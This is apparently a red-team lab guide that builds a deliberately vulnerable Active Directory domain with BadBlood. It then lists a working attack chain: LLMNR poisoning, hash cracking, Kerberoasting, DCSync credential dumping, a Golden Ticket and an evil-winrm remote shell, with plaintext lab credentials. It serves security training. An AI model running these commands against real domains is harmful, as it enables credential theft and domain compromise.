# Lab Setup: BadBlood Active Directory

## Environment

| Component | Details |
|-----------|---------|
| DC | Windows Server 2019 (192.168.84.141) |
| Attacker | Kali Linux (192.168.84.137) |
| Domain | lab.local |
| Admin | Administrator:Test@2026 |

---

## Windows Server Setup

```powershell
# Static IP
New-NetIPAddress -InterfaceAlias Ethernet0 -IPAddress 192.168.84.141 -PrefixLength 24 -DefaultGateway 192.168.84.2

# Install AD DS
Install-WindowsFeature -Name AD-Domain-Services -IncludeManagementTools

# Promote to DC
$pwd = ConvertTo-SecureString "Test@2026" -AsPlainText -Force
Install-ADDSForest -DomainName "lab.local" -DomainNetbiosName "LAB" -InstallDNS -SafeModeAdministratorPassword $pwd -Force

# Install BadBlood
Invoke-WebRequest -Uri "https://github.com/davidprowe/badblood/archive/refs/heads/master.zip" -OutFile "$env:TEMP\badblood.zip"
Expand-Archive -Path "$env:TEMP\badblood.zip" -DestinationPath "$env:TEMP\badblood" -Force
cd "$env:TEMP\badblood\badblood-master"
Get-ChildItem -Recurse *.ps1 | Unblock-File
.\Invoke-BadBlood.ps1   # Type 'badblood' when prompted
```

---

## Kali Setup

```bash
# Verify connectivity
ping -c 3 192.168.84.141
nslookup lab.local 192.168.84.141

# Install tools
sudo apt update
sudo apt install responder impacket-scripts hashcat crackmapexec evil-winrm -y

# Workspace
mkdir -p ~/Desktop/Redteam/badbloodx/lab-1/{captures/hashes,cracked,scripts}
```

---

## Attack Chain Commands

```bash
# Phase 1: LLMNR Poisoning
sudo responder -I eth0 -w -v
# On DC: net use \\fake-share\share

# Phase 2: Hash Cracking
hashcat -m 5600 llmnr_hash.txt /usr/share/wordlists/rockyou.txt --force

# Phase 3: Kerberoasting
GetUserSPNs.py lab.local/Administrator:'Test@2026' -dc-ip 192.168.84.141 -request
hashcat -m 13100 kerberoast_hashes.txt rockyou.txt --force

# Phase 4: DCSyn
secretsdump.py lab.local/Administrator:'Test@2026'@192.168.84.141 -just-dc

# Phase 5: Golden Ticket
ticketer.py -domain lab.local -domain-sid S-1-5-21-XXX -nthash KRBTGT_HASH Administrator
export KRB5CCNAME=Administrator.ccache
evil-winrm -i 192.168.84.141 -u Administrator -H NTLM_HASH
```

---

## Verification

```bash
crackmapexec smb 192.168.84.141 -u 'Administrator' -p 'Test@2026'
# Expected: Pwn3d!
```

---

## Tools Reference

| Tool | Use |
|------|-----|
| Responder | LLMNR/NBT-NS poisoning |
| GetUserSPNs.py | Kerberoasting |
| secretsdump.py | DCSync |
| ticketer.py | Golden Ticket |
| evil-winrm | Remote shell |
| hashcat | Password cracking |

---

**Setup Time: ~15 minutes**
